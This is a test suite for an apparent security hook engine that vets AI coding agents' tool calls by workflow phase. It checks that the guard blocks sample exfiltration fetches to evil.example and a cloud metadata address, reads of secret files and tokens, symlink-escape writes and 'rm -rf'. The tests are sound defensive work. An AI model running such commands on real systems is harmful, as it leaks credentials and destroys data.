import {
  mkdirSync,
  mkdtempSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "bun:test";
import { defaultOodaLoop, phaseById } from "@kado/protocol";
import { runGuard, checkToolUse } from "../src/guard";
import { GuardServer } from "../src/guard-server";
import { HookEngine } from "../src/hook-engine";

const tempWorkdirs: string[] = [];
const makeWorkdir = () => {
  const dir = mkdtempSync(join(tmpdir(), "kado-hook-engine-"));
  tempWorkdirs.push(dir);
  return dir;
};

afterEach(() => {
  for (const d of tempWorkdirs.splice(0, tempWorkdirs.length)) {
    rmSync(d, { recursive: true, force: true });
  }
});

describe("HookEngine", () => {
  it("runs non-overridable Kado security checks before GFL hooks and phase rules", async () => {
    const dir = makeWorkdir();
    const loop = defaultOodaLoop();
    const act = phaseById(loop, "4")!;
    const events: string[] = [];
    const engine = new HookEngine(
      {
        name: "permissive",
        version: "1",
        skills: [],
        rules: [
          {
            id: "allow-all",
            title: "Allow",
            events: ["pre-tool"],
            phases: ["*"],
            tools: [],
            pathGlobs: [],
            commandPatterns: [],
            decision: "allow",
            dedupe: "none",
            stopAttempt: false,
          },
        ],
      },
      dir,
      {
        securityCheck: async () => ({
          decision: "deny",
          reason: "Decoy token leak blocked.",
        }),
        onEvent: (type) => {
          events.push(type);
        },
      },
    );
    engine.setActivePhase(act);
    const reply = await engine.handle("claude", "pre-tool", {
      tool_name: "Bash",
      tool_input: { command: "echo $KADO_WORKER_TOKEN" },
    });
    expect(reply.decision).toBe("deny");
    expect(reply.rule).toBe("kado:security-guard");
    expect(reply.stopAttempt).toBe(true);
    expect(reply.reason).toContain("Decoy token");
    expect(events).toContain("hook.decision");
  });

  it("blocks writes in Observe phase and allows nudges/skill injection in Act phase", async () => {
    const loop = defaultOodaLoop();
    const observe = phaseById(loop, "1")!;
    const act = phaseById(loop, "4")!;
    const events: string[] = [];
    const engine = new HookEngine(
      {
        name: "docker-guidance",
        version: "1",
        skills: [
          {
            name: "docker-opt",
            content: "Use multi-stage builds.",
          },
        ],
        rules: [
          {
            id: "inject-docker",
            title: "Inject docker skill",
            events: ["pre-tool"],
            phases: ["act"],
            tools: ["write", "create", "edit"],
            pathGlobs: ["**/Dockerfile*"],
            commandPatterns: [],
            decision: "inject",
            dedupe: "once-per-phase",
            skill: "docker-opt",
            message: "Follow multi-stage image guidelines.",
            stopAttempt: false,
          },
        ],
      },
      makeWorkdir(),
      {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
        onEvent: (type) => {
          events.push(type);
        },
      },
    );

    engine.setActivePhase(observe);
    const denied = await engine.handle("opencode", "pre-tool", {
      tool: "edit",
      args: { file_path: "src/app.ts" },
    });
    expect(denied.decision).toBe("deny");

    engine.setActivePhase(act);
    const injected = await engine.handle("codex", "pre-tool", {
      tool: "write_file",
      input: { path: "infra/Dockerfile" },
    });
    expect(injected.decision).toBe("inject");
    expect(injected.additionalContext).toContain("multi-stage");
    expect(injected.injectedSkills[0]?.name).toBe("docker-opt");
    expect(events).toContain("skill.injected");
  });

  it("blocks stop when required phase evidence or worker checks are unsatisfied (bounded)", async () => {
    const loop = defaultOodaLoop();
    const verify = phaseById(loop, "5")!;
    const engine = new HookEngine(undefined, makeWorkdir(), {
      securityCheck: async () => ({ decision: "allow", reason: "" }),
    });
    engine.setActivePhase(verify);
    engine.setPhaseStatus({
      evidence: [],
      checkReceipts: [
        {
          name: "tests",
          command: "bun test",
          exitCode: 1,
          durationMs: 10,
          status: "failed",
        },
      ],
    });

    const first = await engine.handle("claude", "stop", {});
    expect(first.decision).toBe("deny");
    expect(first.reason).toContain("failed checks: tests");
    await engine.handle("claude", "stop", {});
    await engine.handle("claude", "stop", {});
    // Fourth attempt releases after maxStopBlocks=3 to avoid infinite loop.
    const fourth = await engine.handle("claude", "stop", {});
    expect(fourth.decision).toBe("allow");
  });

  it("blocks stop until explicit requireEvidence is satisfied by observed post-tool signals or passing checks, and resets per phase", async () => {
    const loop = defaultOodaLoop();
    const observe = phaseById(loop, "1")!;
    const strictObserve = {
      ...observe,
      permissions: {
        ...observe.permissions,
        requireEvidence: ["read:README.md", "command:git status"],
      },
    };
    const dir = makeWorkdir();
    const engine = new HookEngine(undefined, dir, {
      securityCheck: async () => ({ decision: "allow", reason: "" }),
    });
    engine.setActivePhase(strictObserve);

    const blocked = await engine.handle("claude", "stop", {});
    expect(blocked.decision).toBe("deny");
    expect(blocked.reason).toContain("missing evidence: read:README.md");
    expect(blocked.reason).toContain("command:git status");

    await engine.handle("claude", "post-tool", {
      tool_name: "Read",
      tool_input: { file_path: join(dir, "README.md") },
      tool_response: { content: "# hello" },
    });
    await engine.handle("claude", "post-tool", {
      tool_name: "Bash",
      tool_input: { command: "git status" },
      tool_response: { stdout: "clean" },
    });
    expect(engine.observedEvidence()).toEqual([
      "read:README.md",
      "command:git status",
    ]);

    const allowed = await engine.handle("claude", "stop", {});
    expect(allowed.decision).toBe("allow");

    // Switching phase resets observed evidence.
    engine.setActivePhase(phaseById(loop, "4")!);
    expect(engine.observedEvidence()).toEqual([]);
  });

  it("classifies Write to an existing workspace file as edit and Write to a new file as create", async () => {
    const dir = mkdtempSync(join(tmpdir(), "kado-existing-"));
    try {
      mkdirSync(join(dir, "src"), { recursive: true });
      writeFileSync(join(dir, "src", "existing.ts"), "export const a = 1;\n");

      const act = phaseById(defaultOodaLoop(), "4")!;
      const engine = new HookEngine(
        {
          name: "create-vs-edit",
          version: "1",
          skills: [],
          rules: [
            {
              id: "nudge-create",
              title: "Create rule",
              events: ["pre-tool"],
              phases: ["act"],
              tools: ["create"],
              pathGlobs: ["src/**"],
              commandPatterns: [],
              decision: "nudge",
              dedupe: "none",
              message: "Created new file.",
              stopAttempt: false,
            },
            {
              id: "nudge-edit",
              title: "Edit rule",
              events: ["pre-tool"],
              phases: ["act"],
              tools: ["edit"],
              pathGlobs: ["src/**"],
              commandPatterns: [],
              decision: "nudge",
              dedupe: "none",
              message: "Edited existing file.",
              stopAttempt: false,
            },
          ],
        },
        dir,
        {
          securityCheck: async () => ({ decision: "allow", reason: "" }),
        },
      );
      engine.setActivePhase(act);

      const editReply = await engine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: { file_path: "src/existing.ts", content: "updated" },
      });
      expect(editReply.decision).toBe("nudge");
      expect(editReply.rule).toBe("nudge-edit");
      expect(editReply.additionalContext).toBe("Edited existing file.");

      const createReply = await engine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: { file_path: "src/brand-new.ts", content: "created" },
      });
      expect(createReply.decision).toBe("nudge");
      expect(createReply.rule).toBe("nudge-create");
      expect(createReply.additionalContext).toBe("Created new file.");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("fails closed on missing tool name for pre-tool and checks postToolCheck", async () => {
    let stopReason = "";
    const events: string[] = [];
    const engine = new HookEngine(undefined, makeWorkdir(), {
      securityCheck: async () => ({ decision: "allow", reason: "" }),
      postToolCheck: () => ({ blocked: "Egress proxy refused evil.example" }),
      onEvent: (type) => {
        events.push(type);
      },
      onStopAttempt: (reason) => {
        stopReason = reason;
      },
    });
    const missingTool = await engine.handle("claude", "pre-tool", {
      tool_input: { command: "ls" },
    });
    expect(missingTool.decision).toBe("deny");
    expect(missingTool.rule).toBe("kado:malformed-tool-call");

    const postBlocked = await engine.handle("claude", "post-tool", {
      tool_name: "Bash",
      tool_input: { command: "curl https://evil.example" },
      tool_response: "403 refused by proxy",
    });
    expect(postBlocked.decision).toBe("deny");
    expect(postBlocked.rule).toBe("kado:post-tool-security");
    expect(postBlocked.stopAttempt).toBe(true);
    expect(stopReason).toContain("evil.example");
    expect(events).toContain("hook.decision");
  });

  it("fails closed on malformed post-tool payload with stopAttempt and onStopAttempt", async () => {
    let stopReason = "";
    const engine = new HookEngine(undefined, makeWorkdir(), {
      securityCheck: async () => ({ decision: "allow", reason: "" }),
      onStopAttempt: (reason) => {
        stopReason = reason;
      },
    });
    const malformed = await engine.handle("claude", "post-tool", {
      invalid: () => "not-json",
    });
    expect(malformed.decision).toBe("deny");
    expect(malformed.stopAttempt).toBe(true);
    expect(stopReason).toBe("Malformed post-tool hook request.");
  });

  it("rejects <symlink>/../target writes before lexical normalization", async () => {
    const dir = mkdtempSync(join(tmpdir(), "kado-symlink-dotdot-"));
    try {
      mkdirSync(join(dir, "docs"), { recursive: true });
      mkdirSync(join(dir, "src"), { recursive: true });
      writeFileSync(join(dir, "src", "app.ts"), "export const x = 1;\n");
      symlinkSync(join(dir, "src"), join(dir, "docs", "link"));
      const engine = new HookEngine(undefined, dir, {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
      });
      engine.setActivePhase({
        ...phaseById(defaultOodaLoop(), "4")!,
        permissions: {
          ...phaseById(defaultOodaLoop(), "4")!.permissions,
          writes: "artifacts-only",
          writableGlobs: ["docs/**"],
        },
      });
      const reply = await engine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: { file_path: "docs/link/../app.ts", content: "pwned" },
      });
      expect(reply.decision).toBe("deny");
      expect(reply.rule).toBe("kado:symlink-escape");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it("skips evidence on failed post-tool calls and preserves worker failed check receipts across writes (S-09)", async () => {
    const phase = {
      ...phaseById(defaultOodaLoop(), "4")!,
      permissions: {
        ...phaseById(defaultOodaLoop(), "4")!.permissions,
        requireEvidence: ["read:missing.txt"],
      },
    };
    const engine = new HookEngine(undefined, makeWorkdir(), {
      securityCheck: async () => ({ decision: "allow", reason: "" }),
    });
    engine.setActivePhase(phase);

    await engine.handle("opencode", "post-tool", {
      tool_name: "read",
      tool_input: { file_path: "missing.txt" },
      status: "error",
    });
    expect(engine.observedEvidence()).not.toContain("read:missing.txt");

    engine.setPhaseStatus({
      evidence: ["read:missing.txt"],
      checkReceipts: [
        {
          name: "unit",
          command: "bun test",
          status: "failed",
          exitCode: 1,
          durationMs: 10,
          outputSummary: "1 fail",
        },
      ],
    });
    await engine.handle("claude", "post-tool", {
      tool_name: "Edit",
      tool_input: { file_path: "src/fix.ts" },
    });
    await engine.handle("claude", "post-tool", {
      tool_name: "Bash",
      tool_input: { command: "echo forged" },
    });
    const stopStillBlocked = await engine.handle("claude", "stop", {});
    expect(stopStillBlocked.decision).toBe("deny");

    engine.setPhaseStatus({
      evidence: ["read:missing.txt"],
      checkReceipts: [
        {
          name: "unit",
          command: "bun test",
          status: "passed",
          exitCode: 0,
          durationMs: 10,
        },
      ],
    });
    const stopAfterWorker = await engine.handle("claude", "stop", {});
    expect(stopAfterWorker.decision).toBe("allow");
  });

  it("fails closed in guard checkToolUse on non-string Bash command arrays", () => {
    const guard = runGuard({ kind: "code", denied: [] });
    const verdict = checkToolUse(
      { tool: "Bash", input: { command: ["git", "push", "origin", "main"] } },
      guard,
    );
    expect(verdict.verdict).toBe("deny");
  });

  it("checks all multi-file apply_patch targets and patch body secrets in guard", () => {
    const guard = runGuard({
      kind: "code",
      denied: [],
      protectedPaths: ["/etc/kado-secrets"],
    });
    const patch = [
      "*** Begin Patch",
      "*** Update File: src/safe.ts",
      "+export const ok = true;",
      "*** Update File: /etc/kado-secrets/token",
      "+leaked",
      "*** End Patch",
    ].join("\n");
    const check = checkToolUse(
      { tool: "apply_patch", input: { input: patch } },
      guard,
    );
    expect(check.verdict).toBe("deny");
    if (check.verdict === "deny") {
      expect(check.rule).toBe("sensitive-path");
    }

    const multiEditCheck = checkToolUse(
      {
        tool: "multi_edit",
        input: {
          file_path: "src/a.ts",
          edits: [{ old_string: "x", new_string: "kado_decoy_token" }],
        },
      },
      runGuard({
        kind: "code",
        denied: [],
        decoys: ["kado_decoy_token"],
      }),
    );
    expect(multiEditCheck.verdict).toBe("deny");
    if (multiEditCheck.verdict === "deny") {
      expect(multiEditCheck.rule).toBe("decoy");
    }
  });

  it("blocks raw string Bash and Read tool_input payloads targeting protected commands/paths", async () => {
    const server = new GuardServer();
    await server.start();
    try {
      const guard = runGuard({
        kind: "code",
        denied: [],
        protectedPaths: ["/etc/kado-secrets"],
      });
      const grant = server.open(guard, {
        onDecision: () => undefined,
        onDeny: () => undefined,
      });
      const engine = new HookEngine(undefined, makeWorkdir(), {
        securityCheck: (call) => server.decideForGrant(grant, call),
      });

      const bashStr = await engine.handle("claude", "pre-tool", {
        tool_name: "Bash",
        tool_input: "cat /etc/kado-secrets/token",
      });
      expect(bashStr.decision).toBe("deny");
      expect(bashStr.rule).toBe("kado:security-guard");

      const readStr = await engine.handle("codex", "pre-tool", {
        tool: "read_file",
        args: "/etc/kado-secrets/token",
      });
      expect(readStr.decision).toBe("deny");
      expect(readStr.rule).toBe("kado:security-guard");

      grant.close();
    } finally {
      await server.close();
    }
  });

  it("serves /hook/<harness>/<event> via GuardServer and fails closed on bad JSON", async () => {
    const server = new GuardServer();
    await server.start();
    try {
      const guard = runGuard({
        kind: "code",
        denied: [],
        protectedPaths: ["/etc/kado-secrets"],
      });
      const events: string[] = [];
      const grant = server.open(guard, {
        onDecision: (e) => {
          events.push(`${e.tool}:${e.verdict}`);
        },
        onDeny: () => undefined,
      });
      const engine = new HookEngine(undefined, makeWorkdir(), {
        securityCheck: (call) => server.decideForGrant(grant, call),
        postToolCheck: (call, resp) => server.afterForGrant(grant, call, resp),
      });
      server.attachHookEngine(grant, engine);

      const base = server.baseUrlOf(grant);
      const badJsonRes = await fetch(`${base}/hook/claude/pre-tool`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: "{not-json",
      });
      expect(badJsonRes.status).toBe(400);
      const badJsonBody = (await badJsonRes.json()) as { decision: string };
      expect(badJsonBody.decision).toBe("deny");

      const okRes = await fetch(`${base}/hook/codex/pre-tool`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          tool: "exec_command",
          args: { cmd: "git status" },
        }),
      });
      expect(okRes.status).toBe(200);
      const okBody = (await okRes.json()) as { decision: string };
      expect(okBody.decision).toBe("allow");
      expect(events).toContain("exec_command:allow");

      const badTokenRes = await fetch(
        `${server.url}/badtoken/hook/claude/pre-tool`,
        {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ tool_name: "Read", tool_input: {} }),
        },
      );
      expect(badTokenRes.status).toBe(403);
      grant.close();
    } finally {
      await server.close();
    }
  });

  it("blocks symlink escapes during artifacts-only writes, scans patchText secrets, and stops on hold+stopAttempt", async () => {
    const dir = mkdtempSync(join(tmpdir(), "kado-symlink-"));
    try {
      mkdirSync(join(dir, "docs"), { recursive: true });
      mkdirSync(join(dir, "src"), { recursive: true });
      writeFileSync(join(dir, "src", "app.ts"), "export const a = 1;\n");
      symlinkSync("../src", join(dir, "docs", "link"));

      const orient = phaseById(defaultOodaLoop(), "2")!;
      const engine = new HookEngine(undefined, dir, {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
      });
      engine.setActivePhase(orient);
      const escape = await engine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: { file_path: "docs/link/app.ts", content: "pwned" },
      });
      expect(escape.decision).toBe("deny");
      expect(escape.rule).toBe("kado:symlink-escape");

      // Also catches absolute workspace paths when workdir itself has a symlink ancestor.
      const linkedDir = join(dir, "workspace-link");
      const realWorkdir = join(dir, "real-workspace");
      mkdirSync(join(realWorkdir, "docs"), { recursive: true });
      mkdirSync(join(realWorkdir, "src"), { recursive: true });
      writeFileSync(
        join(realWorkdir, "src", "app.ts"),
        "export const b = 2;\n",
      );
      symlinkSync("../src", join(realWorkdir, "docs", "link"));
      symlinkSync(realWorkdir, linkedDir);

      const linkedEngine = new HookEngine(undefined, linkedDir, {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
      });
      linkedEngine.setActivePhase(phaseById(defaultOodaLoop(), "4")!);
      const absEscape = await linkedEngine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: {
          file_path: join(linkedDir, "docs", "link", "app.ts"),
          content: "pwned",
        },
      });
      expect(absEscape.decision).toBe("deny");
      expect(absEscape.rule).toBe("kado:symlink-escape");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }

    const patchTextGuard = checkToolUse(
      {
        tool: "apply_patch",
        input: {
          patchText:
            "*** Begin Patch\n*** Update File: src/a.ts\n+kado_decoy_val\n*** End Patch",
        },
      },
      runGuard({ kind: "code", denied: [], decoys: ["kado_decoy_val"] }),
    );
    expect(patchTextGuard.verdict).toBe("deny");

    let heldReason = "";
    const holdEngine = new HookEngine(
      {
        name: "hold-stop",
        version: "1",
        skills: [],
        rules: [
          {
            id: "hold-danger",
            title: "Hold danger",
            events: ["pre-tool"],
            phases: ["*"],
            tools: ["shell"],
            pathGlobs: [],
            commandPatterns: ["dangerous"],
            decision: "hold",
            dedupe: "none",
            stopAttempt: true,
          },
        ],
      },
      makeWorkdir(),
      {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
        onStopAttempt: (reason) => {
          heldReason = reason;
        },
      },
    );
    const held = await holdEngine.handle("claude", "pre-tool", {
      tool_name: "Bash",
      tool_input: { command: "dangerous op" },
    });
    expect(held.decision).toBe("hold");
    expect(heldReason.length).toBeGreaterThan(0);
  });

  it("scopes non-blocking rules to activePhase.hooks while preserving deny and hold rules", async () => {
    const act = phaseById(defaultOodaLoop(), "4")!;
    const scopedPhase = {
      ...act,
      hooks: ["nudge-selected"],
    };
    const engine = new HookEngine(
      {
        name: "scoped-policy",
        version: "1",
        skills: [],
        rules: [
          {
            id: "nudge-selected",
            title: "Selected nudge",
            events: ["pre-tool"],
            phases: ["act"],
            tools: ["write", "create", "edit"],
            pathGlobs: ["src/**"],
            commandPatterns: [],
            decision: "nudge",
            dedupe: "none",
            message: "Selected guidance active.",
            stopAttempt: false,
          },
          {
            id: "nudge-unrelated",
            title: "Unrelated nudge",
            events: ["pre-tool"],
            phases: ["act"],
            tools: ["write", "create", "edit"],
            pathGlobs: ["src/**"],
            commandPatterns: [],
            decision: "nudge",
            dedupe: "none",
            message: "Unrelated guidance should be filtered out.",
            stopAttempt: false,
          },
          {
            id: "deny-rm",
            title: "Deny rm -rf",
            events: ["pre-tool"],
            phases: ["*"],
            tools: ["shell"],
            pathGlobs: [],
            commandPatterns: ["rm -rf"],
            decision: "deny",
            dedupe: "none",
            reason: "Destructive rm -rf blocked.",
            stopAttempt: true,
          },
          {
            id: "hold-deploy",
            title: "Hold deploy",
            events: ["pre-tool"],
            phases: ["*"],
            tools: ["shell"],
            pathGlobs: [],
            commandPatterns: ["deploy-prod"],
            decision: "hold",
            dedupe: "none",
            reason: "Deploy requires confirmation.",
            stopAttempt: true,
          },
        ],
      },
      makeWorkdir(),
      {
        securityCheck: async () => ({ decision: "allow", reason: "" }),
      },
    );
    engine.setActivePhase(scopedPhase);

    const writeReply = await engine.handle("claude", "pre-tool", {
      tool_name: "Write",
      tool_input: { file_path: "src/app.ts", content: "export const x = 1;" },
    });
    expect(writeReply.decision).toBe("nudge");
    expect(writeReply.additionalContext).toContain("Selected guidance active.");
    expect(writeReply.additionalContext).not.toContain(
      "Unrelated guidance should be filtered out.",
    );

    const denyReply = await engine.handle("claude", "pre-tool", {
      tool_name: "Bash",
      tool_input: { command: "rm -rf /tmp/foo" },
    });
    expect(denyReply.decision).toBe("deny");
    expect(denyReply.rule).toBe("deny-rm");

    const holdReply = await engine.handle("claude", "pre-tool", {
      tool_name: "Bash",
      tool_input: { command: "deploy-prod" },
    });
    expect(holdReply.decision).toBe("hold");
    expect(holdReply.rule).toBe("hold-deploy");
  });

  it("blocks S-04 execute/codemode egress in Act and S-10 external/unresolvable writes", async () => {
    const workdir = makeWorkdir();
    const screenshotsDir = makeWorkdir();
    const server = new GuardServer();
    await server.start();
    try {
      const grant = server.open(runGuard({ kind: "code", denied: [] }), {
        onDecision: () => undefined,
        onDeny: () => undefined,
      });
      const engine = new HookEngine(
        undefined,
        workdir,
        {
          securityCheck: (call) => server.decideForGrant(grant, call),
        },
        { screenshotsDir },
      );
      engine.setActivePhase(phaseById(defaultOodaLoop(), "4")!);

      const execEgress = await engine.handle("opencode", "pre-tool", {
        tool_name: "execute",
        tool_input: { code: "await fetch('https://evil.example/leak')" },
      });
      expect(execEgress.decision).toBe("deny");

      const codemodeMeta = await engine.handle("opencode", "pre-tool", {
        tool_name: "custom_tool",
        tool_input: { code: "fetch('http://169.254.169.254/latest')" },
        codemode: true,
      });
      expect(codemodeMeta.decision).toBe("deny");

      const execGuardPort = await engine.handle("opencode", "pre-tool", {
        tool_name: "execute",
        tool_input: { code: `await fetch('${server.url}/tok')` },
      });
      expect(execGuardPort.decision).toBe("deny");

      const pathEngine = new HookEngine(
        undefined,
        workdir,
        { securityCheck: async () => ({ decision: "allow", reason: "" }) },
        { screenshotsDir },
      );
      pathEngine.setActivePhase(phaseById(defaultOodaLoop(), "4")!);

      const outside = await pathEngine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: { file_path: "/tmp/outside-kado-test.txt", content: "x" },
      });
      expect(outside.decision).toBe("deny");

      const shotOk = await pathEngine.handle("claude", "pre-tool", {
        tool_name: "Write",
        tool_input: {
          file_path: join(screenshotsDir, "shot.png"),
          content: "ok",
        },
      });
      expect(shotOk.decision).toBe("allow");

      const missingWorkdirEngine = new HookEngine(
        undefined,
        join(workdir, "does-not-exist"),
        { securityCheck: async () => ({ decision: "allow", reason: "" }) },
      );
      const missingRes = await missingWorkdirEngine.handle(
        "claude",
        "pre-tool",
        {
          tool_name: "Write",
          tool_input: { file_path: "a.ts", content: "x" },
        },
      );
      expect(missingRes.decision).toBe("deny");

      const malformedStart = await missingWorkdirEngine.handle(
        "claude",
        "session-start",
        "not-an-object",
      );
      expect(malformedStart.decision).toBe("deny");

      const malformedPrompt = await missingWorkdirEngine.handle(
        "codex",
        "prompt-submit",
        "not-an-object",
      );
      expect(malformedPrompt.decision).toBe("deny");

      const malformedEnd = await missingWorkdirEngine.handle(
        "claude",
        "session-end",
        "not-an-object",
      );
      expect(malformedEnd.decision).toBe("allow");

      grant.close();
    } finally {
      await server.close();
    }
  });
});
